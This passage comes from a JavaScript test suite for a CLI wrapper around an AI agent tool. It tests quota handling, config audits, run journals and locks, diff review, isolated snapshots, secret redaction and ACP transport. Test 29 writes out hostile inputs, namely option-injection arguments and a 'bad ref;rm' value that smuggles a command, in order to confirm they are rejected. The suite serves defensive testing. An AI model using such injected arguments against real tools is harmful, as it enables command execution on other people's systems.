  assert.ok((partialRes.json?.warnings ?? []).some((w) => /\/credits probe failed/i.test(w)));

  // Auth required returns exit 11
  const authRes = await runWrapperAsync(['quota'], {
    env: { FAKE_AGY_QUOTA_SCENARIO: 'auth_required' },
  });
  assert.equal(authRes.code, EXIT.AUTH_REQUIRED);
  assert.equal(authRes.json?.status, 'AUTH_REQUIRED');
  assert.equal(authRes.json?.ok, false);

  // All fail returns exit 2
  const allFailRes = await runWrapperAsync(['quota'], {
    env: { FAKE_AGY_QUOTA_SCENARIO: 'all_fail' },
  });
  assert.equal(allFailRes.code, EXIT.AGY_FAILED);
  assert.equal(allFailRes.json?.ok, false);

  // A zero remaining fraction or an explicit limit message means exhausted, even on exit 0
  const exhaustedOut = JSON.stringify({
    command: { data: { config: { groups: [{ buckets: [{ label: '5-hour', remaining_fraction: 0 }] }] } } },
    response: 'You have hit your 5-hour limit.',
  });
  const exhaustedRes = await runWrapperAsync(['quota'], {
    env: {
      FAKE_AGY_USAGE_STDOUT: exhaustedOut,
      FAKE_AGY_CREDITS_STDOUT: JSON.stringify({ remaining_credits: 0 }),
      FAKE_AGY_QUOTA_STDOUT: JSON.stringify({ command: { data: { groups: [{ buckets: [{ remaining_fraction: 0 }] }] } } }),
    },
  });
  assert.equal(exhaustedRes.code, EXIT.QUOTA_EXHAUSTED);
  assert.equal(exhaustedRes.json?.status, 'QUOTA_EXHAUSTED');
  assert.equal(exhaustedRes.json?.ok, false);
  assert.match(exhaustedRes.json?.error ?? '', /\/usage/);

  // A used-up window in one model group (Claude/GPT) must not exhaust an
  // account whose Gemini windows still have capacity, even with zero credits.
  const mixedOut = JSON.stringify({
    command: {
      data: {
        groups: [
          { name: 'Gemini Models', buckets: [{ remaining_fraction: 0.21 }, { remaining_fraction: 0.99 }] },
          { name: 'Claude and GPT models', buckets: [{ remaining_fraction: 0.5 }, { remaining_fraction: 0 }] },
        ],
      },
    },
    response: 'You have hit your 5-hour limit, it will refresh in 1 hour.',
  });
  const mixedRes = await runWrapperAsync(['quota'], {
    env: {
      FAKE_AGY_USAGE_STDOUT: mixedOut,
      FAKE_AGY_CREDITS_STDOUT: JSON.stringify({ remaining_credits: 0 }),
    },
  });
  assert.equal(mixedRes.code, EXIT.SUCCESS);
  assert.equal(mixedRes.json?.status, 'SUCCESS');
});

test('26b. deeper doctor audits /config 1.5.19 auto_reason, stdio MCP servers, MDM admin_settings.json, and permissions.allow', async () => {
  await withTempDir(async (dir) => {
    const fakeHome = path.join(dir, 'home');
    const cfgDir = path.join(fakeHome, '.gemini', 'config');
    const agyDir = path.join(fakeHome, '.gemini', 'antigravity-cli');
    const pluginMcpDir = path.join(cfgDir, 'plugins', 'my-plugin');
    fs.mkdirSync(pluginMcpDir, { recursive: true });
    fs.mkdirSync(agyDir, { recursive: true });

    // Configure user stdio MCP + plugin stdio MCP (and a disabled one that should be ignored)
    fs.writeFileSync(
      path.join(cfgDir, 'mcp_config.json'),
      JSON.stringify({
        mcpServers: {
          'local-tools': { command: 'node', args: ['server.js'] },
          'off-server': { command: 'node', disabled: true },
          'http-only': { serverUrl: 'https://example.com/mcp' },
        },
      }),
      'utf8',
    );
    fs.writeFileSync(
      path.join(pluginMcpDir, 'mcp_config.json'),
      JSON.stringify({ mcpServers: { 'plug-stdio': { command: 'python', args: ['-m', 'srv'] } } }),
      'utf8',
    );

    // MDM admin_settings.json
    fs.writeFileSync(
      path.join(agyDir, 'admin_settings.json'),
      JSON.stringify({
        pluginsDisabled: true,
        permissionPreset: 'enterprise-strict',
        routeWebFetch: true,
      }),
      'utf8',
    );

    // settings.json permissions.allow with placeholder, empty command(), and Windows command rule
    fs.writeFileSync(
      path.join(agyDir, 'settings.json'),
      JSON.stringify({
        permissions: {
          allow: [
            'command(<insert-cmd>)',
            'command()',
            'command(git status)',
            'command(regex:^git\\s+status$)',
          ],
        },
      }),
      'utf8',
    );

    // Scrub proxy env vars so routeWebFetchWithoutProxy triggers deterministically
    const cleanProxyEnv = { ...baseEnv() };
    for (const k of ['HTTPS_PROXY', 'https_proxy', 'HTTP_PROXY', 'http_proxy']) {
      delete cleanProxyEnv[k];
    }
    cleanProxyEnv.CLAUDE_AGY_HOME = fakeHome;
    cleanProxyEnv.FAKE_AGY_CONFIG_AUTO_UNAVAILABLE_REASON = 'Account tier does not support native Auto mode (v1.5.19)';

    const res = await runWrapperAsync(['doctor'], { rawEnv: cleanProxyEnv });
    assert.equal(res.code, EXIT.AUTO_UNAVAILABLE);
    assert.equal(res.json?.status, 'AUTO_UNAVAILABLE');
    assert.match(res.json?.error ?? '', /Auto mode is unavailable according to agy \/config/i);
    assert.equal(res.json?.config_check?.auto_available, false);
    assert.equal(res.json?.config_check?.auto_reason, 'Account tier does not support native Auto mode (v1.5.19)');
    assert.ok(
      (res.json?.warnings ?? []).some((w) => /Auto mode reported unavailable by \/config/i.test(w)),
      'Expected /config auto unavailable warning',
    );

    // stdio MCP server discovery
    const mcpNames = (res.json?.stdio_mcp_servers ?? []).map((s) => `${s.source}:${s.name}`).sort();
    assert.deepEqual(mcpNames, ['plugin:my-plugin:plug-stdio', 'user:local-tools']);

    // MDM admin_settings audit
    assert.equal(res.json?.admin_settings?.present, true);
    assert.equal(res.json?.admin_settings?.pluginsDisabled, true);
    assert.equal(res.json?.admin_settings?.permissionPreset, 'enterprise-strict');
    assert.equal(res.json?.admin_settings?.routeWebFetch, true);
    assert.equal(res.json?.admin_settings?.routeWebFetchWithoutProxy, true);
    assert.ok((res.json?.warnings ?? []).some((w) => /pluginsDisabled=true/i.test(w)));
    assert.ok((res.json?.warnings ?? []).some((w) => /permissionPreset="enterprise-strict"/i.test(w)));
    assert.ok((res.json?.warnings ?? []).some((w) => /routeWebFetch without an active HTTP\/HTTPS proxy/i.test(w)));

    // permissions.allow audit
    assert.deepEqual(res.json?.permissions_audit?.placeholder_entries, ['command(<insert-cmd>)']);
    assert.deepEqual(res.json?.permissions_audit?.empty_command_entries, ['command()']);
    assert.ok(
      (res.json?.permissions_audit?.windows_command_rules ?? []).includes('command(git status)'),
      'Expected Windows non-regex command() rule to be flagged',
    );
    assert.ok((res.json?.warnings ?? []).some((w) => /placeholder <\.\.\.> entries/i.test(w)));
    assert.ok((res.json?.warnings ?? []).some((w) => /empty command\(\) entry/i.test(w)));
    assert.ok((res.json?.warnings ?? []).some((w) => /Windows AGY v1\.5\.8\+/i.test(w)));
  });
});

test('26d. doctor reads the live nested /config shape without inferring Auto availability from agentMode', async () => {
  const liveShape = JSON.stringify({
    command: { data: { config: { agentMode: 'auto', toolPermission: 'request-review' } } },
  });
  const res = await runWrapperAsync(['doctor'], {
    env: { FAKE_AGY_CONFIG_STDOUT: liveShape },
  });
  assert.equal(res.code, EXIT.SUCCESS);
  assert.equal(res.json?.config_check?.agent_mode, 'auto');
  assert.equal(res.json?.config_check?.auto_available, null);
  assert.ok(
    (res.json?.warnings ?? []).some((w) => /could not be confirmed from \/config/i.test(w)),
    'A saved agentMode must not be reported as proof of account-level Auto availability',
  );
});

test('26c. doctor detects hung stdio MCP server when models probe times out', async () => {
  await withTempDir(async (dir) => {
    const fakeHome = path.join(dir, 'home');
    const cfgDir = path.join(fakeHome, '.gemini', 'config');
    fs.mkdirSync(cfgDir, { recursive: true });
    fs.writeFileSync(
      path.join(cfgDir, 'mcp_config.json'),
      JSON.stringify({ mcpServers: { 'hung-stdio': { command: 'node', args: ['hang.js'] } } }),
      'utf8',
    );

    const res = await runWrapperAsync(['doctor'], {
      timeoutMs: 35000,
      env: {
        CLAUDE_AGY_HOME: fakeHome,
        FAKE_AGY_MODELS_HANG_MS: '25000',
      },
    });
    assert.equal(res.code, EXIT.TIMEOUT);
    assert.equal(res.json?.status, 'TIMEOUT');
    assert.ok(
      (res.json?.warnings ?? []).some((w) => /timed out while 1 stdio MCP server/i.test(w)),
      `Expected stdio MCP hang warning, got: ${JSON.stringify(res.json?.warnings)}`,
    );
  });
});

// ---------------------------------------------------------------------------
// 27. --progress <path> atomic <=8 KiB snapshot, tool dedup & subagents[]
// ---------------------------------------------------------------------------
test('27. --progress writes atomic <=8 KiB snapshot with ACTIVE/DONE tool dedup and subagent_info.subagents[] parsing', async () => {
  await withTempDir(async (dir) => {
    const promptPath = writePromptFile(dir, 'Run subagents with progress tracking.');
    const progressPath = path.join(dir, 'state', 'progress.json');

    const res = await runWrapperAsync(
      ['run', '--prompt-file', promptPath, '--cwd', dir, '--no-git-diff', '--progress', progressPath],
      { env: { FAKE_AGY_SCENARIO: 'active_done_subagents' } },
    );

    assert.equal(res.code, EXIT.SUCCESS);
    assert.equal(res.json?.ok, true);
    assert.equal(fs.existsSync(progressPath), true, 'Expected --progress snapshot file on disk');

    const raw = fs.readFileSync(progressPath, 'utf8');
    assert.ok(Buffer.byteLength(raw, 'utf8') <= 8 * 1024, 'Progress snapshot must be <= 8 KiB');

    const snap = JSON.parse(raw);
    assert.equal(snap.status, 'completed');
    assert.equal(snap.conversation_id, 'conv-sub-1');
    assert.equal(snap.steps_seen, 5);

    // Duplicate ACTIVE + DONE events for tc-1 and tc-2 must dedup to 2 entries both DONE
    assert.equal(snap.tool_calls.length, 2, `Expected 2 deduped tool calls, got: ${JSON.stringify(snap.tool_calls)}`);
    const tc1 = snap.tool_calls.find((t) => t.id === 'tc-1');
    const tc2 = snap.tool_calls.find((t) => t.id === 'tc-2');
    assert.equal(tc1?.name, 'view_file');
    assert.equal(tc1?.status, 'DONE');
    assert.equal(tc2?.name, 'grep_search');
    assert.equal(tc2?.status, 'DONE');

    // subagent_info.subagents[] must be parsed and deduped
    assert.equal(
      snap.subagents.length,
      2,
      `Expected 2 parsed subagents from subagent_info.subagents[], got: ${JSON.stringify(snap.subagents)}`,
    );
    const sa1 = snap.subagents.find((s) => s.id === 'sa-1');
    const sa2 = snap.subagents.find((s) => s.id === 'sa-2');
    assert.equal(sa1?.name, 'researcher');
    assert.equal(sa1?.status, 'DONE');
    assert.equal(sa2?.name, 'verifier');
    assert.equal(sa2?.status, 'DONE');
  });
});

// ---------------------------------------------------------------------------
// 28. runs.jsonl journal, runs subcommand, --resume-last, conversation locks
// ---------------------------------------------------------------------------
test('28. runs.jsonl journal, runs subcommand, --resume-last, and concurrent/stale conversation locks', async () => {
  await withTempDir(async (dir) => {
    const cacheDir = path.join(dir, 'cache');
    const workA = path.join(dir, 'work-a');
    const workB = path.join(dir, 'work-b');
    fs.mkdirSync(workA, { recursive: true });
    fs.mkdirSync(workB, { recursive: true });
    const promptPath = writePromptFile(dir, 'Journaled run.');

    // Run 1 in workA
    const r1 = await runWrapperAsync(
      ['run', '--prompt-file', promptPath, '--cwd', workA, '--no-git-diff'],
      { env: { CLAUDE_AGY_CACHE_DIR: cacheDir, FAKE_AGY_CONVERSATION_ID: 'conv-journal-a1' } },
    );
    assert.equal(r1.code, EXIT.SUCCESS);

    // Run 2 in workB
    const r2 = await runWrapperAsync(
      ['run', '--prompt-file', promptPath, '--cwd', workB, '--no-git-diff'],
      { env: { CLAUDE_AGY_CACHE_DIR: cacheDir, FAKE_AGY_CONVERSATION_ID: 'conv-journal-b1' } },
    );
    assert.equal(r2.code, EXIT.SUCCESS);

    // Run 3 in workA
    const r3 = await runWrapperAsync(
      ['run', '--prompt-file', promptPath, '--cwd', workA, '--no-git-diff'],
      { env: { CLAUDE_AGY_CACHE_DIR: cacheDir, FAKE_AGY_CONVERSATION_ID: 'conv-journal-a2' } },
    );
    assert.equal(r3.code, EXIT.SUCCESS);

    // Verify runs.jsonl exists and `runs` subcommand filters & returns newest-first
    assert.equal(fs.existsSync(path.join(cacheDir, 'runs.jsonl')), true);
    const listAll = await runWrapperAsync(['runs', '--limit', '10'], {
      env: { CLAUDE_AGY_CACHE_DIR: cacheDir },
    });
    assert.equal(listAll.code, EXIT.SUCCESS);
    assert.equal(listAll.json?.runs?.length, 3);
    assert.equal(listAll.json?.runs?.[0]?.conversation_id, 'conv-journal-a2');

    const listA = await runWrapperAsync(['runs', '--cwd', workA, '--limit', '1'], {
      env: { CLAUDE_AGY_CACHE_DIR: cacheDir },
    });
    assert.equal(listA.code, EXIT.SUCCESS);
    assert.equal(listA.json?.runs?.length, 1);
    assert.equal(listA.json?.runs?.[0]?.conversation_id, 'conv-journal-a2');

    // --resume-last resolves conv-journal-a2 for workA
    const resumeRec = path.join(dir, 'resume-last-record.json');
    const resumeRes = await runWrapperAsync(
      ['run', '--resume-last', '--prompt-file', promptPath, '--cwd', workA, '--no-git-diff'],
      {
        env: {
          CLAUDE_AGY_CACHE_DIR: cacheDir,
          FAKE_AGY_RECORD_FILE: resumeRec,
          FAKE_AGY_CONVERSATION_ID: 'conv-journal-a2',
        },
      },
    );
    assert.equal(resumeRes.code, EXIT.SUCCESS);
    const rec = JSON.parse(fs.readFileSync(resumeRec, 'utf8'));
    assert.equal(rec.argv[rec.argv.indexOf('--conversation') + 1], 'conv-journal-a2');
    assert.equal(rec.argv.includes('--resume'), false);

    // Live-PID lock blocks concurrent --resume with exit 1 and never spawns fake-agy
    const liveLock = acquireConversationLock(cacheDir, 'conv-lock-live');
    assert.equal(liveLock.acquired, true);
    try {
      const lockMarker = path.join(dir, 'lock-marker.log');
      const blocked = await runWrapperAsync(
        ['run', '--resume', 'conv-lock-live', '--prompt-file', promptPath, '--cwd', workA, '--no-git-diff'],
        { env: { CLAUDE_AGY_CACHE_DIR: cacheDir, FAKE_AGY_SPAWN_MARKER: lockMarker } },
      );
      assert.equal(blocked.code, EXIT.USAGE_ERROR);
      assert.equal(blocked.json?.status, 'USAGE_ERROR');
      assert.equal(blocked.json?.dispatched, false);
      assert.match(blocked.json?.error ?? '', /already active/i);
      const lockSpawns = readSpawnLog(lockMarker);
      assert.equal(
        lockSpawns.length,
        0,
        `Locked conversation must fail fast without spawning agy (not even --version), got: ${JSON.stringify(lockSpawns)}`,
      );
    } finally {
      liveLock.release();
    }

    // Stale dead-PID lock is reaped cleanly
    const deadChild = spawnSync(process.execPath, ['-e', 'process.exit(0)'], { windowsHide: true });
    const deadPid = deadChild.pid ?? 999999;
    const lockHash = crypto.createHash('sha256').update('conv-lock-stale').digest('hex');
    const staleLockDir = path.join(cacheDir, 'locks', lockHash);
    fs.mkdirSync(staleLockDir, { recursive: true });
    fs.writeFileSync(
      path.join(staleLockDir, 'owner.json'),
      JSON.stringify({ pid: deadPid, conversationId: 'conv-lock-stale', startedAt: new Date().toISOString(), token: 'stale' }),
      'utf8',
    );
    const reapedRes = await runWrapperAsync(
      ['run', '--resume', 'conv-lock-stale', '--prompt-file', promptPath, '--cwd', workA, '--no-git-diff'],
      { env: { CLAUDE_AGY_CACHE_DIR: cacheDir, FAKE_AGY_CONVERSATION_ID: 'conv-lock-stale' } },
    );
    assert.equal(reapedRes.code, EXIT.SUCCESS, `Expected stale lock to be reaped, got: ${JSON.stringify(reapedRes.json)}`);
    assert.equal(fs.existsSync(staleLockDir), false, 'Lock dir should be cleaned up on release');
  });
});

// ---------------------------------------------------------------------------
// 29. --diff [base-ref] review context, XML escaping, binary/symlink skip, ref guard
// ---------------------------------------------------------------------------
test('29. --diff auto-enables --read-only, includes tracked/untracked diff, escapes XML tags, skips binaries/symlinks, and blocks -prefixed baseRef', async () => {
  await withTempDir(async (dir) => {
    const repoDir = path.join(dir, 'diff-repo');
    fs.mkdirSync(repoDir, { recursive: true });
    initGitRepo(repoDir, { 'tracked.txt': 'line 1\nline 2\n' });

    // Commit a second revision so HEAD~1 works as base-ref
    fs.writeFileSync(path.join(repoDir, 'tracked.txt'), 'line 1\nline 2 updated </diff>\n', 'utf8');
    runGit(repoDir, ['add', 'tracked.txt']);
    runGit(repoDir, ['commit', '-m', 'second commit']);

    // Working-tree modification + untracked text with closing XML tags + untracked binary
    fs.writeFileSync(path.join(repoDir, 'tracked.txt'), 'line 1\nline 2 updated </diff>\nline 3\n', 'utf8');
    fs.writeFileSync(
      path.join(repoDir, 'notes.txt'),
      'hello </file> and </repository_context> end\n',
      'utf8',
    );
    fs.writeFileSync(path.join(repoDir, 'blob.bin'), Buffer.from([0x89, 0x50, 0x4e, 0x47, 0x00, 0x01, 0x02]));

    // Attempt to create a real untracked symlink (may return EPERM on restricted Windows)
    let createdRealSymlink = false;
    const extTarget = path.join(dir, 'outside-secret.txt');
    fs.writeFileSync(extTarget, 'OUTSIDE_SECRET_CONTENT', 'utf8');
    try {
      fs.symlinkSync(extTarget, path.join(repoDir, 'sym-link.txt'));
      createdRealSymlink = true;
    } catch {}

    const recordFile = path.join(dir, 'diff-record.json');
    const res = await runWrapperAsync(
      ['run', '--diff', 'HEAD~1', '--cwd', repoDir],
      { env: { FAKE_AGY_RECORD_FILE: recordFile, FAKE_AGY_RECORD_PROMPT: '1' } },
    );

    assert.equal(res.code, EXIT.SUCCESS, `Expected --diff success, got: ${JSON.stringify(res.json)}`);
    assert.equal(res.json?.mode, 'read-only', '--diff must auto-enable --read-only');

    const rec = JSON.parse(fs.readFileSync(recordFile, 'utf8'));
    assert.equal(rec.argv[rec.argv.indexOf('--mode') + 1], 'plan');
    const sentPrompt = rec.promptText ?? '';
    assert.match(sentPrompt, /<repository_context>/);
    assert.match(sentPrompt, /<diff base="HEAD~1">/);
    assert.match(sentPrompt, /\+line 2 updated &lt;\/diff&gt;/, 'Tracked diff closing </diff> tag must be escaped');
    assert.match(sentPrompt, /<file path="notes\.txt" status="untracked">/);
    assert.match(sentPrompt, /hello &lt;\/file&gt; and &lt;\/repository_context&gt; end/, 'Untracked XML closing tags must be escaped');
    assert.ok(!sentPrompt.includes('blob.bin'), 'Binary untracked file must be skipped');
    if (createdRealSymlink) {
      assert.ok(!sentPrompt.includes('OUTSIDE_SECRET_CONTENT'), 'Symlink target must never be read into diff');
    } else {
      // Fallback symlink-skipping verification when OS forbids creating symlinks in sandbox
      const origLstat = fs.lstatSync;
      const fakeSymFile = path.join(repoDir, 'fake-sym.txt');
      fs.writeFileSync(fakeSymFile, 'SHOULD_NOT_BE_READ', 'utf8');
      try {
        fs.lstatSync = (p, ...rest) => {
          const st = origLstat.call(fs, p, ...rest);
          if (path.resolve(String(p)).toLowerCase() === path.resolve(fakeSymFile).toLowerCase()) {
            return { ...st, isSymbolicLink: () => true, isFile: () => false };
          }
          return st;
        };
        const ctx = collectGitDiffContext({ cwd: repoDir });
        assert.ok(
          ctx.skipped_files.some((s) => s.path === 'fake-sym.txt' && s.reason === 'symlink'),
          `Expected fake-sym.txt to be skipped as symlink, got: ${JSON.stringify(ctx.skipped_files)}`,
        );
        assert.ok(!ctx.diff_text.includes('SHOULD_NOT_BE_READ'));
      } finally {
        fs.lstatSync = origLstat;
        fs.rmSync(fakeSymFile, { force: true });
      }
    }

    // Block dash-prefixed baseRef option injection (exit 1, never spawned)
    const badMarker = path.join(dir, 'diff-bad.log');
    for (const badArgs of [
      ['run', '--diff=--output=/tmp/pwned', '--cwd', repoDir],
      ['run', '--diff', '--exec=evil', '--cwd', repoDir],
      ['run', '--diff', 'bad ref;rm', '--cwd', repoDir],
    ]) {
      const badRes = await runWrapperAsync(badArgs, { env: { FAKE_AGY_SPAWN_MARKER: badMarker } });
      assert.equal(badRes.code, EXIT.USAGE_ERROR, `Expected exit 1 for ${badArgs.join(' ')}`);
      assert.equal(badRes.json?.status, 'USAGE_ERROR');
      assert.equal(fs.existsSync(badMarker), false);
    }
    assert.throws(() => collectGitDiffContext({ cwd: repoDir, baseRef: '--output=/tmp/x' }), /Invalid baseRef/i);
  });
});

// ---------------------------------------------------------------------------
// 30. --isolated clean-workspace snapshot
// ---------------------------------------------------------------------------
test('30. --isolated strips .git/AGENTS.md/CLAUDE.md/.agents/.claude, detects unexpected_in_readonly, and deletes temp dir on exit', async () => {
  await withTempDir(async (dir) => {
    const repoDir = path.join(dir, 'iso-repo');
    fs.mkdirSync(repoDir, { recursive: true });
    initGitRepo(repoDir, {
      'src/app.js': 'console.log("hello");\n',
      'AGENTS.md': 'secret agent prompt\n',
      'CLAUDE.md': 'secret claude prompt\n',
      '.agents/rules/r.md': 'rule\n',
      '.claude/settings.json': '{"a":1}\n',
    });

    const promptPath = writePromptFile(dir, 'Inspect isolated snapshot.');
    const recordFile = path.join(dir, 'iso-record.json');
    const mut = JSON.stringify([{ op: 'write', path: 'src/app.js', content: 'mutated in snapshot\n' }]);

    const res = await runWrapperAsync(
      ['run', '--isolated', '--prompt-file', promptPath, '--cwd', repoDir],
      {
        env: {
          FAKE_AGY_RECORD_FILE: recordFile,
          FAKE_AGY_RECORD_FILES: '1',
          FAKE_AGY_MUTATE_JSON: mut,
        },
      },
    );

    assert.equal(res.code, EXIT.SUCCESS);
    assert.equal(res.json?.mode, 'read-only');

    const rec = JSON.parse(fs.readFileSync(recordFile, 'utf8'));
    assert.notEqual(
      path.resolve(rec.cwd).toLowerCase(),
      path.resolve(repoDir).toLowerCase(),
      'Isolated execution cwd must be a separate temp snapshot directory',
    );
    // Temp snapshot dir must be deleted on exit
    assert.equal(fs.existsSync(rec.cwd), false, `Isolated temp dir must be cleaned up: ${rec.cwd}`);

    // Stripped files must NOT exist inside snapshot; source file MUST exist
    const entries = rec.workspaceEntries ?? [];
    assert.ok(entries.includes('src/app.js'));
    for (const forbidden of ['.git', 'AGENTS.md', 'CLAUDE.md', '.agents', '.claude']) {
      assert.equal(
        entries.some((e) => e === forbidden || e.startsWith(`${forbidden}/`)),
        false,
        `Stripped path "${forbidden}" must not exist in isolated snapshot`,
      );
    }

    // Detects unexpected_in_readonly in snapshot while leaving real repo untouched
    assert.equal(res.json?.changed_files?.isolated, true);
    assert.deepEqual(res.json?.changed_files?.modified, ['src/app.js']);
    assert.equal(res.json?.changed_files?.unexpected_in_readonly, true);
    assert.ok((res.json?.warnings ?? []).some((w) => /unexpected.*read-only/i.test(w)));
    assert.equal(fs.readFileSync(path.join(repoDir, 'src/app.js'), 'utf8'), 'console.log("hello");\n');
  });
});

test('30a. Isolated snapshot fails closed on ambiguous Git enumeration and preserves non-repo support', async () => {
  await withTempDir(async (dir) => {
    const repoDir = path.join(dir, 'repo');
    fs.mkdirSync(repoDir, { recursive: true });
    initGitRepo(repoDir, { 'tracked.txt': 'tracked\n', '.gitignore': 'ignored-sentinel.txt\n' });
    fs.writeFileSync(path.join(repoDir, 'ignored-sentinel.txt'), 'sentinel\n', 'utf8');
    // Keep .git metadata present so a failed probe cannot be mistaken for a
    // genuine non-repository, while making git ls-files fail deterministically.
    fs.renameSync(path.join(repoDir, '.git', 'index'), path.join(repoDir, '.git', 'index.saved'));
    fs.mkdirSync(path.join(repoDir, '.git', 'index'));
    assert.throws(() => createIsolatedSnapshot({ cwd: repoDir }), /git ls-files failed|git rev-parse failed in repository/i);
    assert.equal(fs.readFileSync(path.join(repoDir, 'ignored-sentinel.txt'), 'utf8'), 'sentinel\n');

    const nonRepo = path.join(dir, 'non-repo');
    fs.mkdirSync(nonRepo, { recursive: true });
    fs.writeFileSync(path.join(nonRepo, 'plain.txt'), 'plain\n', 'utf8');
    const snapshot = createIsolatedSnapshot({ cwd: nonRepo });
    try {
      assert.equal(snapshot.fileCount, 1);
      assert.equal(fs.readFileSync(path.join(snapshot.snapshotDir, 'plain.txt'), 'utf8'), 'plain\n');
    } finally {
      snapshot.cleanup();
    }

    const bareRepo = path.join(dir, 'bare.git');
    fs.mkdirSync(bareRepo, { recursive: true });
    runGit(bareRepo, ['init', '--bare']);
    assert.throws(() => createIsolatedSnapshot({ cwd: bareRepo }), /without a work tree/i);
  });
});

// ---------------------------------------------------------------------------
// 31. --redact & --nonce-fence
// ---------------------------------------------------------------------------
test('31. --redact scrubs AWS, GitHub, GCP, Bearer JWT, and PEM keys before output & --output-file; --nonce-fence wraps response with UUID fence', async () => {
  await withTempDir(async (dir) => {
    const promptPath = writePromptFile(dir, 'Return secrets and fence output.');
    const outputFile = path.join(dir, 'redacted-out.json');

    const res = await runWrapperAsync(
      ['run', '--redact', '--nonce-fence', '--prompt-file', promptPath, '--cwd', dir, '--no-git-diff', '--output-file', outputFile],
      { env: { FAKE_AGY_SCENARIO: 'secret_leak_output' } },
    );

    assert.equal(res.code, EXIT.SUCCESS);
    assert.equal(res.json?.ok, true);

    const rawSecrets = [
      'AKIAIOSFODNN7EXAMPLE',
      FAKE_GH_TOKEN,
      FAKE_GCP_KEY,
      'eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9',
      'MIIEFAKEPRIVATEKEYDATA0123456789ABCDEF',
    ];

    const fileContent = fs.readFileSync(outputFile, 'utf8');
    for (const secret of rawSecrets) {
      assert.equal(res.stdout.includes(secret), false, `Stdout must not leak raw secret: ${secret}`);
      assert.equal(fileContent.includes(secret), false, `--output-file must not leak raw secret: ${secret}`);
    }

    const resp = res.json?.response ?? '';
    for (const tag of ['[REDACTED:AWS_KEY]', '[REDACTED:GITHUB_TOKEN]', '[REDACTED:GOOGLE_API_KEY]', '[REDACTED:BEARER_TOKEN]', '[REDACTED:PRIVATE_KEY]']) {
      assert.ok(resp.includes(tag), `Expected ${tag} in redacted response`);
    }
    assert.equal(res.json?.structured_output?.leaked_gh, '[REDACTED:GITHUB_TOKEN]');
    assert.ok((res.json?.warnings ?? []).some((w) => /Redacted \d+ potential secret/i.test(w)));

    // Nonce fence validation
    const nonceInfo = res.json?.response_nonce;
    assert.ok(nonceInfo && typeof nonceInfo.nonce === 'string');
    assert.match(nonceInfo.nonce, /^[0-9a-f]{8}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{12}$/i);
    assert.equal(nonceInfo.begin, `===AGY-RESPONSE-BEGIN-${nonceInfo.nonce}===`);
    assert.equal(nonceInfo.end, `===AGY-RESPONSE-END-${nonceInfo.nonce}===`);
    assert.ok(resp.startsWith(`${nonceInfo.begin}\n`));
    assert.ok(resp.endsWith(`\n${nonceInfo.end}`));
  });
});

// ---------------------------------------------------------------------------
// 32. --transport acp end-to-end tests
// ---------------------------------------------------------------------------
test('32. --transport acp: Auto turn with empty launch cwd, fail-closed acp_no_auto (17), read-only reject_once (15), session/resume re-apply, and session/cancel', async () => {
  await withTempDir(async (dir) => {
    const promptPath = writePromptFile(dir, 'Run via ACP transport.');

    // 32a. End-to-end Auto turn
    const recAutoFile = path.join(dir, 'acp-auto.json');
    const autoRes = await runWrapperAsync(
      ['run', '--transport', 'acp', '--prompt-file', promptPath, '--cwd', dir, '--no-git-diff', '--model', 'gemini-3-pro'],
      { env: { FAKE_AGY_RECORD_FILE: recAutoFile } },
    );
    assert.equal(autoRes.code, EXIT.SUCCESS, `ACP auto turn failed: ${JSON.stringify(autoRes.json)}`);
    assert.equal(autoRes.json?.ok, true);
    assert.equal(autoRes.json?.provenance?.transport, 'acp');
    assert.equal(autoRes.json?.conversation_id, 'acp-sess-1');
    assert.match(autoRes.json?.response ?? '', /^ACP chunk 1; ACP chunk 2/);
    assert.deepEqual(autoRes.json?.usage, { input_tokens: 15, output_tokens: 7 });

    const recAuto = JSON.parse(fs.readFileSync(recAutoFile, 'utf8'));
    assert.notEqual(
      path.resolve(recAuto.acp.launchCwd).toLowerCase(),
      path.resolve(dir).toLowerCase(),
      'ACP process launch cwd must be an isolated empty temp dir != session cwd',
    );
    assert.equal(
      path.resolve(recAuto.acp.sessionCwd).toLowerCase(),
      path.resolve(dir).toLowerCase(),
    );
    assert.ok(recAuto.acp.appliedConfigs.some((c) => c.configId === 'mode' && c.value === 'auto'));
    assert.ok(recAuto.acp.appliedConfigs.some((c) => c.configId === 'model' && c.value === 'gemini-3-pro'));

    // 32a2. ACP can return exhaustion as ordinary assistant text; it must not
    // be reported as a successful answer.
    const quotaRes = await runWrapperAsync(
      ['run', '--transport', 'acp', '--prompt-file', promptPath, '--cwd', dir, '--no-git-diff'],
      {
        env: {
          FAKE_AGY_ACP_RESPONSE:
            '⚠ Individual quota reached. Please upgrade your subscription to increase your limits. Resets in 120h13m40s.',
        },
      },
    );
    assert.equal(quotaRes.code, EXIT.QUOTA_EXHAUSTED, JSON.stringify(quotaRes.json));
    assert.equal(quotaRes.json?.status, 'QUOTA_EXHAUSTED');
    assert.equal(quotaRes.json?.ok, false);
    assert.match(quotaRes.json?.error ?? '', /Individual quota reached/);

    // 32b. Fail-closed AUTO_UNAVAILABLE (exit 17) when session/new omits auto mode
    const noAutoRes = await runWrapperAsync(
      ['run', '--transport', 'acp', '--prompt-file', promptPath, '--cwd', dir, '--no-git-diff'],
      { env: { FAKE_AGY_SCENARIO: 'acp_no_auto' } },
    );
    assert.equal(noAutoRes.code, EXIT.AUTO_UNAVAILABLE);
    assert.equal(noAutoRes.json?.status, 'AUTO_UNAVAILABLE');
    assert.equal(noAutoRes.json?.ok, false);

    // 32c. --read-only over ACP is refused: no enforceable --settings policy
    const permRoRes = await runWrapperAsync(
      ['run', '--transport', 'acp', '--read-only', '--prompt-file', promptPath, '--cwd', dir, '--no-git-diff'],
      { env: { FAKE_AGY_SCENARIO: 'acp_permission_write' } },
    );
    assert.equal(permRoRes.code, EXIT.USAGE_ERROR);
    assert.equal(permRoRes.json?.status, 'USAGE_ERROR');
    assert.match(permRoRes.json?.error ?? '', /ACP transport cannot enforce/i);

    // 32c-1. ACP from userConfig is checked after the config merge, so
    // --read-only cannot reach ACP just because --transport was omitted.
    const configAcpRoRes = await runWrapperAsync(
      ['run', '--read-only', '--prompt-file', promptPath, '--cwd', dir, '--no-git-diff'],
      { env: { FAKE_AGY_SCENARIO: 'success', CLAUDE_PLUGIN_OPTION_DEFAULT_TRANSPORT: 'acp' } },
    );
    assert.equal(configAcpRoRes.code, EXIT.USAGE_ERROR);
    assert.match(configAcpRoRes.json?.error ?? '', /ACP transport cannot enforce/i);

    // 32c-2. Auto mode rejects client-side permission prompts instead of widening permissions
